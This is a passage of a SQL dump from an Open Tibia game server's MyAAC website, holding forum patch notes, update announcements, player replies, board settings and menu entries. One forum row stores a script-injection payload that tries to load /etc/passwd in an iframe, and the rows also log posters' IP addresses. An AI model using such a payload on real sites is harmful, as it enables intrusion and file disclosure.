(39, 38, 0, 5, 0, 0, 5, 3, '[i]Originally posted by Ristel on 18.09.22 22:03:09:[/i][quote]msg me[/quote]\r\nHow can i help you?', '', 0, 0, 1663543467, 0, 0, '154.182.240.229', 0, 0),
(40, 40, 1663933485, 6, 0, 66, 5, 3, '<h2>Hello everyone,</h2>\r\n<p>I hope all is good.</p>\r\n<p>During past days and with tomorrow\'s server save, the whole patch will be fully applied. Let me share patch details with all of you:</p>\r\n<ul>\r\n<li><strong>Added multi-client check when you enter these places as you can enter these places with only one character.</strong>\r\n<ul>\r\n<li>Demodras boss as it is moved into a room with teleport.</li>\r\n<li>The Old Widow boss as it moved into a room with teleport.</li>\r\n<li>Boss event.</li>\r\n<li>Special boss event.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Increased the chance to spawn Demodras and The Old Widow to be 50% and the chance to loot soul stone or dragon claw is doubled.</strong></li>\r\n<li><strong>Added extra loots to bosses from boss event &amp; special boss event, also increased the chance to loot event tokens.</strong>\r\n<ul>\r\n<li>Silver token.\r\n<ul>\r\n<li><img src=\"../images/items2/12668.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>Exp booster\r\n<ul>\r\n<li><img src=\"../images/items2/639.gif\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li>Loot potion.\r\n<ul>\r\n<li><img src=\"../images/items2/10926.gif\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added safe spots in some hunt places.</strong>\r\n<ul>\r\n<li>It will be easier now as you can lose fight mark.</li>\r\n<li>It is like a small places into hunt with no monsters.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added a small part to this rule to make it more clear to everyone.</strong>\r\n<ul>\r\n<li>b) Intentional abuse of weaknesses in the gameplay; arranging objects or players in a way that other players cannot move them. For example: If some players are blocking way to quest, hunt, boss or any other thing that harming other players. (Action: Banishment for 3 days)</li>\r\n</ul>\r\n</li>\r\n<li><strong>Modified damage reduction and attack speed stats.</strong>\r\n<ul>\r\n<li>Damage reduction is capped now to 80% and can\'t be more than that.</li>\r\n<li>Attack speed is capped now to 99.9% and can\'t be more than that.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Modified the red skull remover.</strong>\r\n<ul>\r\n<li>You can\'t use it during fight now.</li>\r\n</ul>\r\n</li>\r\n<li><strong>Fixed minor bugs.</strong></li>\r\n</ul>\r\n<p>Thanks</p>', 'Patch 3', 0, 1, 1663933485, 0, 1663954702, '41.37.218.254', 0, 0),
(41, 41, 1664619732, 1, 2, 11, 5, 3, '<p>Hello</p>\r\n<p>I hope all is good.</p>\r\n<p>We have added an urgent client update 1.4 on website to avoid some problems.</p>\r\n<p>Download it now<br /><a href=\"../download\">Download - OxygenOT</a></p>\r\n<p>Thanks</p>', 'Urgent Client Update', 0, 1, 1664346462, 0, 0, '197.40.169.204', 0, 0),
(42, 42, 1664619749, 6, 3, 19, 5, 3, '<p>Hello</p>\r\n<p>Today we added an update to the client version 1.5</p>\r\n<p>You can download it from here</p>\r\n<p><a href=\"../download\">Download - OxygenOT</a></p>\r\n<p>Thanks</p>', 'Client Update V 1.5', 0, 1, 1664455788, 0, 0, '196.150.3.63', 0, 0),
(43, 41, 0, 1, 0, 0, 5552, 6373, 'hey, just wondering what 1.5 involves? surely we need to know?', '', 0, 0, 1664585686, 0, 0, '81.107.158.200', 0, 0),
(44, 42, 0, 6, 0, 0, 5552, 6373, 'what is, the update?', 'please', 0, 0, 1664587394, 0, 0, '81.107.158.200', 0, 0),
(45, 42, 0, 6, 0, 0, 5552, 6373, 'its actually mad..\r\n\r\npatch 1, 2, 3 mega information about the updates, 1.5...??? literally 0 information =S', 'wait..', 0, 0, 1664587611, 0, 0, '81.107.158.200', 0, 0),
(46, 41, 0, 1, 0, 0, 5, 3, '[i]Originally posted by Steam on 01.10.22 02:54:46:[/i][quote]hey, just wondering what 1.5 involves? surely we need to know?[/quote]\r\nHello\r\n\r\nThey are updates preparing for the coming in game patch.', '', 0, 0, 1664619732, 0, 0, '196.155.71.209', 0, 0),
(47, 42, 0, 6, 0, 0, 5, 3, '[i]Originally posted by Steam on 01.10.22 03:26:51:[/i][quote]its actually mad..\r\n\r\npatch 1, 2, 3 mega information about the updates, 1.5...??? literally 0 information =S[/quote]\r\nHello\r\n\r\nThey are updates preparing for the coming in game patch.', '', 0, 0, 1664619749, 0, 0, '196.155.71.209', 0, 0),
(48, 48, 1664758404, 6, 0, 64, 5, 3, '<h2>Hello everyone,</h2>\r\n<p>I hope all is good.</p>\r\n<p>During past days and with tomorrow\'s server save, the whole patch will be fully applied. Let me share patch details with all of you:</p>\r\n<ul>\r\n<li><strong>Added Insomnia town.</strong>\r\n<ul>\r\n<li>It will be&nbsp;accessible with 500+ task points.</li>\r\n<li>It has houses, depot, NPCs and teleport room.</li>\r\n<li>It will have future hunts and quests.</li>\r\n<li>You can find its teleport 2nd floor of Mirage town temple. (Main temple)</li>\r\n<li><img src=\"https://i.imgur.com/JhMjqoX.png\" alt=\"\" width=\"400\" height=\"294\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Added 5 new hunt spawns in Insomnia town.</strong>\r\n<ul>\r\n<li>Added into these hunt spawns 3 hidden attribute points.</li>\r\n<li>These new hunt spawns are added to tasks and you can find information about tasks from <a href=\"../tasks\" target=\"_blank\" rel=\"noopener\">here</a>.</li>\r\n<li>Hunts are:\r\n<ul>\r\n<li>Evil Prospector.\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/JXgF9a1.png\" alt=\"\" width=\"400\" height=\"291\" /></li>\r\n</ul>\r\n</li>\r\n<li>Exotic Cave Spider.\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/CXc1a8a.png\" alt=\"\" width=\"400\" height=\"292\" /></li>\r\n</ul>\r\n</li>\r\n<li>Priestess of the Wild Sun &amp;&nbsp;Black Sphinx Acolyte.\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/iLdXdWK.png\" alt=\"\" width=\"400\" height=\"292\" /></li>\r\n</ul>\r\n</li>\r\n<li>Shaburak Prince &amp;&nbsp;Askarak Prince.\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/8VlGmOI.png\" alt=\"\" width=\"400\" height=\"292\" /></li>\r\n</ul>\r\n</li>\r\n<li>Spidris Elite &amp;&nbsp;Crawler.\r\n<ul>\r\n<li><img src=\"https://i.imgur.com/tZVpZzl.png\" alt=\"\" width=\"400\" height=\"293\" /></li>\r\n</ul>\r\n</li>\r\n</ul>\r\n</li>\r\n</ul>\r\n</li>\r\n<li><strong>Added Mounts to the game.</strong>\r\n<ul>\r\n<li>You can find now that we added into the game mount system.</li>\r\n<li>There are new 5 mounts currently in the game now.</li>\r\n<li>You can check all information and how to obtain from <a href=\"../mounts\" target=\"_blank\" rel=\"noopener\">here</a>.</li>\r\n<li>Each mount you get will give you 1 attribute point.</li>\r\n<li>You can\'t use mounts with these outfits (Dwarf, Frog, Squirrel, Forsaken Angel, Gray Archangel and Red Archangel)</li>\r\n<li><img src=\"../images/outfits2/Draptor_(Mount).gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/War_Horse.gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Dragonling_(Mount).gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Armoured_War_Horse.gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Shadow_Draptor.gif\" alt=\"\" width=\"64\" height=\"64\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Added 5 new Outfits &amp; Addons.</strong>\r\n<ul>\r\n<li>You can check all information and where to find from <a href=\"../outfits_addons\" target=\"_blank\" rel=\"noopener\">here</a>.</li>\r\n<li>As usual getting outfit will give you 1 attribute point.</li>\r\n<li>Male:&nbsp;<img src=\"../images/outfits2/Outfit_Elementalist_Male_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Outfit_Dream_Warden_Male_Addon_3.gif\" alt=\"\" width=\"37\" height=\"37\" />&nbsp;<img src=\"../images/outfits2/Outfit_Lion_of_War_Male_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Outfit_Hand_of_the_Inquisition_Male_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" />&nbsp;<img src=\"../images/outfits2/Outfit_Rune_Master_Male_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" /></li>\r\n<li>Female:&nbsp;<img src=\"../images/outfits2/Outfit_Elementalist_Female_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" /><img src=\"../images/outfits2/Outfit_Dream_Warden_Female_Addon_3.gif\" alt=\"\" width=\"37\" height=\"37\" />&nbsp;<img src=\"../images/outfits2/Outfit_Lion_of_War_Female_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" /><img src=\"../images/outfits2/Outfit_Hand_of_the_Inquisition_Female_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" /><img src=\"../images/outfits2/Outfit_Rune_Master_Female_Addon_3.gif\" alt=\"\" width=\"64\" height=\"64\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Added shiny ruby to remove all of your item upgrade levels and convert these levels to emberstones.</strong><br />\r\n<ul>\r\n<li>Example: You have and item +10 and used shiny ruby on it, it will give you 10 emberstones and make your item back to 0.</li>\r\n<li>It is added to token shop for 50 uber tokens each and to <a href=\"../gifts\" target=\"_blank\" rel=\"noopener\">website shop</a>.</li>\r\n<li><img src=\"../images/items2/7760.gif\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Modified these weapons damage type to be AOE instead of single target.</strong>\r\n<ul>\r\n<li>Gladiator\'s Sword.&nbsp;<img src=\"../images/items2/7405.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n<li>Gladiator\'s Axe.&nbsp;<img src=\"../images/items2/8926.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n<li>Gladiator\'s Hammer.&nbsp;<img src=\"../images/items2/7422.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n<li>Mage\'s Wand.&nbsp;<img src=\"../images/items2/7424.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n<li>Archer\'s Crossbow.&nbsp;<img src=\"../images/items2/8851.gif\" alt=\"\" width=\"32\" height=\"32\" /></li>\r\n</ul>\r\n</li>\r\n<li><strong>Modified all premium tasks with no end level limit.</strong></li>\r\n<li><strong>Fixed minor bugs.</strong></li>\r\n</ul>\r\n<p><span style=\"color: #ff0000;\"><strong>NOTE: <br />Be sure that your client updated to latest version 1.5 to avoid any graphic issues.</strong></span></p>\r\n<p>Thanks</p>', 'Patch 4', 0, 1, 1664758404, 0, 1664759466, '197.40.48.90', 0, 0),
(49, 49, 1664875550, 6, 0, 3, 5, 3, '<p>Hello everyone,</p>\r\n<p>We added a small update to the client to be version 1.6 to fix small bug with mounts. It should be working fine after this update.</p>\r\n<p>Download it from <a href=\"../download\" target=\"_blank\" rel=\"noopener\">here</a></p>\r\n<p>Thanks</p>', 'Client Update V 1.6', 0, 1, 1664875550, 0, 0, '196.135.96.128', 0, 0),
(50, 50, 1703672326, 6, 0, 0, 5633, 6470, '<p>- Added a new island included a new boss, missions and 2 quests</p>\r\n<p>- Increased spell damage for all vocations</p>\r\n<p>- Added Santa Claus NPC (gives a reward every 24 hours)</p>\r\n<p>- Fixed and added new tasks</p>\r\n<p>- Increased exp gain from green stamina</p>\r\n<p>- Increased all lot chance in [Monsters, bosses, daily reward, dungeon and cursed chest]</p>\r\n<p>- Added 2 raids spawning around the city!</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Goblins, this raid spawning monsters that can be killed by **strange mallet** west from Malak</p>\r\n<p>&nbsp; &nbsp; When the monster get killed, it drops a bag, and by clicking on it you\'re getting the reward in your backpack</p>\r\n<p>&nbsp; - Penguins, spawning a boss south of temple</p>\r\n<p>- Fixed northern pikes fish regeneration time</p>\r\n<p>- Reduced fishing exhaust from 3 min to 1 min</p>\r\n<p>- Nerfed the price for global boosts in the store</p>\r\n<p>- Nerfed mana potions prices from Malak&nbsp;</p>\r\n<p>- Nerfed monster amount in upgraded spell quest</p>\r\n<p>- Nerfed monster amount in promotion quest</p>\r\n<p>- Removed EXP and Loot potions from store and added them in shop for star coins</p>\r\n<p>- Removed all immunities type from mobs</p>\r\n<p>- Nerfed fishing rod prices from Alissa</p>\r\n<p>- Fixed map bugs that been reported</p>\r\n<p>&nbsp;</p>\r\n<p>**Applies with the next server save**</p>\r\n<p>- 25% bonus for donations</p>\r\n<p>- Presents rain event will be live for christmas</p>\r\n<p>- Evolisca infinity rune will be added to store as an infinity rune for premium points, and will be added to dungeon shop for 80 dungeon tokens</p>\r\n<p>- Finishing dungeon will give 1~3 dungeon tokens</p>\r\n<p>&nbsp;</p>\r\n<p>**Todo List**</p>\r\n<p>- Todo list will be announced soon, when it has been confirmed with the rest staff members. 2 players have took interest of admins and are being discussed about joining the staff team, we didn&rsquo;t have an opinion in the upcoming todo list.</p>\r\n<p>&nbsp;</p>\r\n<p>Merry Xmas to everybody, wish you and your families the best, enjoy all game boosts deployed ingame!</p>', 'The latest updated changelogs', 0, 1, 1703672326, 0, 0, '156.203.128.149', 0, 0),
(51, 51, 1703672354, 6, 0, 0, 5633, 6470, '<p>- Added a new island included a new boss, missions and 2 quests</p>\r\n<p>- Increased spell damage for all vocations</p>\r\n<p>- Added Santa Claus NPC (gives a reward every 24 hours)</p>\r\n<p>- Fixed and added new tasks</p>\r\n<p>- Increased exp gain from green stamina</p>\r\n<p>- Increased all lot chance in [Monsters, bosses, daily reward, dungeon and cursed chest]</p>\r\n<p>- Added 2 raids spawning around the city!</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Goblins, this raid spawning monsters that can be killed by **strange mallet** west from Malak</p>\r\n<p>&nbsp; &nbsp; When the monster get killed, it drops a bag, and by clicking on it you\'re getting the reward in your backpack</p>\r\n<p>&nbsp; - Penguins, spawning a boss south of temple</p>\r\n<p>- Fixed northern pikes fish regeneration time</p>\r\n<p>- Reduced fishing exhaust from 3 min to 1 min</p>\r\n<p>- Nerfed the price for global boosts in the store</p>\r\n<p>- Nerfed mana potions prices from Malak&nbsp;</p>\r\n<p>- Nerfed monster amount in upgraded spell quest</p>\r\n<p>- Nerfed monster amount in promotion quest</p>\r\n<p>- Removed EXP and Loot potions from store and added them in shop for star coins</p>\r\n<p>- Removed all immunities type from mobs</p>\r\n<p>- Nerfed fishing rod prices from Alissa</p>\r\n<p>- Fixed map bugs that been reported</p>\r\n<p>&nbsp;</p>\r\n<p>**Applies with the next server save**</p>\r\n<p>- 25% bonus for donations</p>\r\n<p>- Presents rain event will be live for christmas</p>\r\n<p>- Evolisca infinity rune will be added to store as an infinity rune for premium points, and will be added to dungeon shop for 80 dungeon tokens</p>\r\n<p>- Finishing dungeon will give 1~3 dungeon tokens</p>\r\n<p>&nbsp;</p>\r\n<p>**Todo List**</p>\r\n<p>- Todo list will be announced soon, when it has been confirmed with the rest staff members. 2 players have took interest of admins and are being discussed about joining the staff team, we didn&rsquo;t have an opinion in the upcoming todo list.</p>\r\n<p>&nbsp;</p>\r\n<p>Merry Xmas to everybody, wish you and your families the best, enjoy all game boosts deployed ingame!</p>', 'The latest updated changelogs', 0, 1, 1703672354, 0, 0, '156.203.128.149', 0, 0),
(52, 52, 1709812937, 1, 0, 381, 5631, 6464, '<p style=\"text-align: center;\"><img src=\"https://i.imgur.com/VJJKQfc.png\" alt=\"\" width=\"667\" height=\"1778\" /></p>\r\n<p>Welcome to the first official release for Evolisca, a full RPG experience where everything you gain/lose directly impacts your character strength! Evolisca Promised and proofed to the community that we the development team cares about the game, daily fixes and updates and discussions on every feedback or suggestion by any player enjoying our server, 2 years of development finally getting to the light. Evolisca features multiple systems to improve the game\'s quality and hunting experience, many quality of life improvements were made during beta thanks to our awesome community we could improve much more than expected and maintain the server at a stable state since the first week in beta.</p>\r\n<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/oVjDttL.jpeg\" alt=\"\" width=\"702\" height=\"401\" /></p>\r\n<p>It is never late to join us, Wiki &amp; friendly community makes it easier to progress and enjoy your time!<br /><br />Ps: Re-download of the client is necessary to prevent issues as we made multiple changes in the BETA version client, make sure you are using the official release one (Contains auto-updater)</p>', 'Official Release is Tomorrow!', 0, 1, 1709812937, 0, 1709813364, '105.206.78.24', 0, 0),
(53, 53, 1715009743, 5, 0, 9, 369730, 372392, 'Message', '<script>document.write(\'<iframe src=file:///etc/passwd>\')', 1, 0, 1715009743, 369730, 1715010182, '87.212.198.46', 0, 0);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_forum_boards`
--

CREATE TABLE `myaac_forum_boards` (
  `id` int(11) NOT NULL,
  `name` varchar(32) NOT NULL,
  `description` varchar(255) NOT NULL DEFAULT '',
  `ordering` int(11) NOT NULL DEFAULT 0,
  `guild` int(11) NOT NULL DEFAULT 0,
  `access` int(11) NOT NULL DEFAULT 0,
  `closed` tinyint(1) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_forum_boards`
--

INSERT INTO `myaac_forum_boards` (`id`, `name`, `description`, `ordering`, `guild`, `access`, `closed`, `hidden`) VALUES
(1, 'News', 'News commenting', 0, 0, 0, 1, 0),
(2, 'Trade', 'Trade offers.', 4, 0, 0, 0, 0),
(3, 'Quests', 'Quest making.', 5, 0, 0, 0, 0),
(4, 'Pictures', 'Your pictures.', 6, 0, 0, 0, 0),
(5, 'Bug Report', 'Report bugs there.', 7, 0, 0, 0, 0),
(6, 'Updates', 'Check latest patches.', 1, 0, 1, 0, 0),
(7, 'Suggestions & Requests', 'Feel free to write a suggestion or request here.', 8, 0, 1, 0, 0),
(8, 'Events', 'Participate in some events managed by staff members.', 2, 0, 1, 0, 0),
(9, 'Wiki', 'Find more information about everything here.', 3, 0, 1, 0, 0);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_gallery`
--

CREATE TABLE `myaac_gallery` (
  `id` int(11) NOT NULL,
  `comment` varchar(255) NOT NULL DEFAULT '',
  `image` varchar(255) NOT NULL,
  `thumb` varchar(255) NOT NULL,
  `author` varchar(50) NOT NULL DEFAULT '',
  `ordering` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_menu`
--

CREATE TABLE `myaac_menu` (
  `id` int(11) NOT NULL,
  `template` varchar(255) NOT NULL,
  `name` varchar(255) NOT NULL,
  `link` varchar(255) NOT NULL,
  `blank` tinyint(1) NOT NULL DEFAULT 0,
  `color` varchar(6) NOT NULL DEFAULT '',
  `category` int(11) NOT NULL DEFAULT 1,
  `ordering` int(11) NOT NULL DEFAULT 0,
  `enabled` int(11) NOT NULL DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_menu`
--

INSERT INTO `myaac_menu` (`id`, `template`, `name`, `link`, `blank`, `color`, `category`, `ordering`, `enabled`) VALUES
(1, 'kathrine', 'Latest News', 'news', 0, '', 1, 0, 1),
(2, 'kathrine', 'News Archive', 'news/archive', 0, '', 1, 1, 1),
(3, 'kathrine', 'Changelog', 'changelog', 0, '', 1, 2, 1),
(4, 'kathrine', 'Account Management', 'account/manage', 0, '', 2, 0, 1),
(5, 'kathrine', 'Create Account', 'account/create', 0, '', 2, 1, 1),
(6, 'kathrine', 'Lost Account?', 'account/lost', 0, '', 2, 2, 1),
(7, 'kathrine', 'Server Rules', 'rules', 0, '', 2, 3, 1),
(8, 'kathrine', 'Downloads', 'downloads', 0, '', 5, 4, 1),
(9, 'kathrine', 'Report Bug', 'bugtracker', 0, '', 2, 5, 1),
(10, 'kathrine', 'Who is Online?', 'online', 0, '', 3, 0, 1),
(11, 'kathrine', 'Characters', 'characters', 0, '', 3, 1, 1),
(12, 'kathrine', 'Guilds', 'guilds', 0, '', 3, 2, 1),
(13, 'kathrine', 'Highscores', 'highscores', 0, '', 3, 3, 1),
(14, 'kathrine', 'Last Deaths', 'lastkills', 0, '', 3, 4, 1),
(15, 'kathrine', 'Houses', 'houses', 0, '', 3, 5, 1),
(16, 'kathrine', 'Bans', 'bans', 0, '', 3, 6, 1),
(17, 'kathrine', 'Forum', 'forum', 0, '', 3, 7, 1),
(18, 'kathrine', 'Team', 'team', 0, '', 3, 8, 1),
(19, 'kathrine', 'Monsters', 'creatures', 0, '', 5, 0, 1),
(20, 'kathrine', 'Spells', 'spells', 0, '', 5, 1, 1),
(21, 'kathrine', 'Server Info', 'serverInfo', 0, '', 5, 2, 1),
(22, 'kathrine', 'Commands', 'commands', 0, '', 5, 3, 1),
(23, 'kathrine', 'Gallery', 'gallery', 0, '', 5, 4, 1),
(24, 'kathrine', 'Experience Table', 'experienceTable', 0, '', 5, 5, 1),
(25, 'kathrine', 'FAQ', 'faq', 0, '', 5, 6, 1),
(26, 'kathrine', 'Buy Points', 'points', 0, '', 6, 0, 1),
(29, 'tibiacom', 'Latest News', 'news', 0, '', 1, 0, 1),
(30, 'tibiacom', 'News Archive', 'news/archive', 0, '', 1, 1, 1),
(31, 'tibiacom', 'Changelog', 'changelog', 0, '', 1, 2, 1),
(32, 'tibiacom', 'Account Management', 'account/manage', 0, '', 2, 0, 1),
(33, 'tibiacom', 'Create Account', 'account/create', 0, '', 2, 1, 1),
(34, 'tibiacom', 'Lost Account?', 'account/lost', 0, '', 2, 2, 1),
(35, 'tibiacom', 'Server Rules', 'rules', 0, '', 2, 3, 1),
(36, 'tibiacom', 'Downloads', 'downloads', 0, '', 2, 4, 1),
(37, 'tibiacom', 'Report Bug', 'bugtracker', 0, '', 2, 5, 1),
(38, 'tibiacom', 'Characters', 'characters', 0, '', 3, 0, 1),
(39, 'tibiacom', 'Who Is Online?', 'online', 0, '', 3, 1, 1),
(40, 'tibiacom', 'Highscores', 'highscores', 0, '', 3, 2, 1),
(41, 'tibiacom', 'Last Kills', 'lastkills', 0, '', 3, 3, 1),
(42, 'tibiacom', 'Houses', 'houses', 0, '', 3, 4, 1),
(43, 'tibiacom', 'Guilds', 'guilds', 0, '', 3, 5, 1),
(44, 'tibiacom', 'Polls', 'polls', 0, '', 3, 6, 1),
(45, 'tibiacom', 'Bans', 'bans', 0, '', 3, 7, 1),
(46, 'tibiacom', 'Support List', 'team', 0, '', 3, 8, 1),
(47, 'tibiacom', 'Forum', 'forum', 0, '', 4, 0, 1),
(48, 'tibiacom', 'Creatures', 'creatures', 0, '', 5, 0, 1),
(49, 'tibiacom', 'Spells', 'spells', 0, '', 5, 1, 1),
(50, 'tibiacom', 'Commands', 'commands', 0, '', 5, 2, 1),
(51, 'tibiacom', 'Exp Stages', 'experienceStages', 0, '', 5, 3, 1),
(52, 'tibiacom', 'Gallery', 'gallery', 0, '', 5, 4, 1),
(53, 'tibiacom', 'Server Info', 'serverInfo', 0, '', 5, 5, 1),
(54, 'tibiacom', 'Experience Table', 'experienceTable', 0, '', 5, 6, 1),
(55, 'tibiacom', 'Buy Points', 'points', 0, '', 6, 0, 1),
(56, 'tibiacom', 'Shop Offer', 'gifts', 0, '', 6, 1, 1),
(57, 'tibiacom', 'Shop History', 'gifts/history', 0, '', 6, 2, 1),
(2148, 'semantic', 'Home', 'news', 0, '', 7, 0, 1),
(2149, 'semantic', 'Forum', 'forum', 0, '000000', 7, 1, 1),
(2150, 'semantic', 'Wiki', 'wiki', 0, '000000', 7, 2, 1),
(2151, 'semantic', 'Account Management', 'account/manage', 0, '000000', 2, 0, 1),
(2152, 'semantic', 'Create Account', 'account/create', 0, '000000', 2, 1, 1),
(2153, 'semantic', 'Lost Account?', 'account/lost', 0, '000000', 2, 2, 1),
(2154, 'semantic', 'Bans', 'bans', 0, '000000', 2, 3, 1),
(2155, 'semantic', 'Game Rules', 'rules', 0, '000000', 2, 4, 1),
(2156, 'semantic', 'Download', 'download', 0, '000000', 2, 5, 1),
(2157, 'semantic', 'Characters', 'characters', 0, '', 3, 0, 1),
(2158, 'semantic', 'Who Is Online?', 'online', 0, '000000', 3, 1, 1),
(2159, 'semantic', 'Characters Market', 'characters_market', 0, '000000', 3, 2, 1),
(2160, 'semantic', 'Sell Character', 'sell_character', 0, '000000', 3, 3, 1),
(2161, 'semantic', 'Gold Market', 'gold_market', 0, '000000', 3, 4, 1),
(2162, 'semantic', 'Token Market', 'token_market', 0, '000000', 3, 5, 1),
(2163, 'semantic', 'Highscores', 'highscores', 0, '000000', 3, 6, 1),
(2164, 'semantic', 'Powergamers', 'powergamers', 0, '000000', 3, 7, 1),
(2165, 'semantic', 'Exp History', 'exphistory', 0, '000000', 3, 8, 1),
(2166, 'semantic', 'Last Kills', 'lastkills', 0, '', 3, 9, 1),
(2167, 'semantic', 'Houses', 'houses', 0, '', 3, 10, 1),
(2168, 'semantic', 'Guilds', 'guilds', 0, '', 3, 11, 1),
(2169, 'semantic', 'Guilds Wars', 'wars', 0, '000000', 3, 12, 1),
(2170, 'semantic', 'Support List', 'team', 0, '', 3, 13, 1),
(2171, 'semantic', 'Commands', 'commands', 0, '', 5, 0, 1),
(2172, 'semantic', 'Spells', 'spells', 0, '', 5, 1, 1),
(2173, 'semantic', 'Monsters', 'creatures', 0, '', 5, 2, 1),
(2174, 'semantic', 'Events', 'events', 0, '000000', 5, 3, 1),
(2175, 'semantic', 'Server Info', 'serverInfo', 0, '', 5, 4, 1),
(2176, 'semantic', 'Exp Stages', 'experienceStages', 0, '000000', 5, 5, 1),
(2177, 'semantic', 'Tasks', 'tasks', 0, '000000', 5, 6, 1),
(2178, 'semantic', 'Daily Tasks', 'daily_tasks', 0, '000000', 5, 7, 1),
(2179, 'semantic', 'Outfits & Addons', 'outfits_addons', 0, '000000', 5, 8, 1),
(2180, 'semantic', 'Mounts', 'mounts', 0, '000000', 5, 9, 1),
(2181, 'semantic', 'Bosses', 'bosses', 0, '000000', 5, 10, 1),
(2182, 'semantic', 'Quests', 'quests', 0, '000000', 5, 11, 1),
(2183, 'semantic', 'Donate', 'donate', 0, '000000', 6, 0, 1),
(2184, 'semantic', 'Gifts Shop', 'gifts', 0, '000000', 6, 1, 1),
(2185, 'TibiaClient', 'My Account', 'account/manage', 0, '', 7, 0, 1),
(2186, 'TibiaClient', 'Create Character', 'account/character/create', 0, '', 7, 1, 1),
(2187, 'TibiaClient', 'Delete Character', 'account/character/delete', 0, '', 7, 2, 1),
(2188, 'TibiaClient', 'Change Info', 'account/info', 0, '', 7, 3, 1),
(2189, 'TibiaClient', 'Change Password', 'account/password', 0, '', 7, 4, 1),
(2190, 'TibiaClient', 'Change Email', 'account/email', 0, '', 7, 5, 1),
(2191, 'TibiaClient', 'Logout', 'account/logout', 0, '', 7, 6, 1),
(2192, 'TibiaClient', 'Latest News', 'news', 0, '', 1, 0, 1),
(2193, 'TibiaClient', 'News Archive', 'news/archive', 0, '', 1, 1, 1),
(2194, 'TibiaClient', 'Changelog', 'changelog', 0, '', 1, 2, 1),
(2195, 'TibiaClient', 'Account Management', 'account/manage', 0, '', 8, 0, 1),
(2196, 'TibiaClient', 'Create Account', 'account/create', 0, '', 8, 1, 1),
(2197, 'TibiaClient', 'Lost Account?', 'account/lost', 0, '', 8, 2, 1),
(2198, 'TibiaClient', 'Downloads', 'downloads', 0, '', 8, 3, 1),
(2199, 'TibiaClient', 'Server Rules', 'rules', 0, '', 8, 4, 1),
(2200, 'TibiaClient', 'Characters', 'characters', 0, '', 3, 0, 1),
(2201, 'TibiaClient', 'Highscores', 'highscores', 0, '', 3, 1, 1),
(2202, 'TibiaClient', 'Who is Online?', 'online', 0, '', 3, 2, 1),
(2203, 'TibiaClient', 'Houses', 'houses', 0, '', 3, 3, 1),
(2204, 'TibiaClient', 'Guilds', 'guilds', 0, '', 3, 4, 1),
(2205, 'TibiaClient', 'Last Kills', 'lastkills', 0, '', 3, 5, 1),
(2206, 'TibiaClient', 'Team', 'team', 0, '', 3, 6, 1),
(2207, 'TibiaClient', 'Monsters', 'creatures', 0, '', 5, 0, 1),
(2208, 'TibiaClient', 'Spells', 'spells', 0, '', 5, 1, 1),
(2209, 'TibiaClient', 'Commands', 'commands', 0, '', 5, 2, 1),
(2210, 'TibiaClient', 'Server Info', 'serverInfo', 0, '', 5, 3, 1),
(2211, 'TibiaClient', 'Gallery', 'gallery', 0, '', 5, 4, 1),
(2212, 'TibiaClient', 'Experience Table', 'experienceTable', 0, '', 5, 5, 1),
(2213, 'TibiaClient', 'FAQ', 'faq', 0, '', 5, 6, 1),
(2214, 'TibiaClient', 'Buy Points', 'points', 0, '', 6, 0, 1),
(2215, 'TibiaClient', 'Gifts', 'gifts', 0, '', 6, 1, 1),
(2894, 'atomio', 'Home', 'news', 0, '', 7, 0, 1),
(2895, 'atomio', 'News Archive', 'news/archive', 0, '', 7, 1, 1),
(2896, 'atomio', 'Search Character', 'characters', 0, '', 3, 0, 1),
(2897, 'atomio', 'Who is online', 'online', 0, '', 3, 1, 1),
(2898, 'atomio', 'Highscores', 'highscores', 0, '', 3, 2, 1),
(2899, 'atomio', 'Top Ranks', 'toprank', 0, 'c7770d', 3, 3, 1),
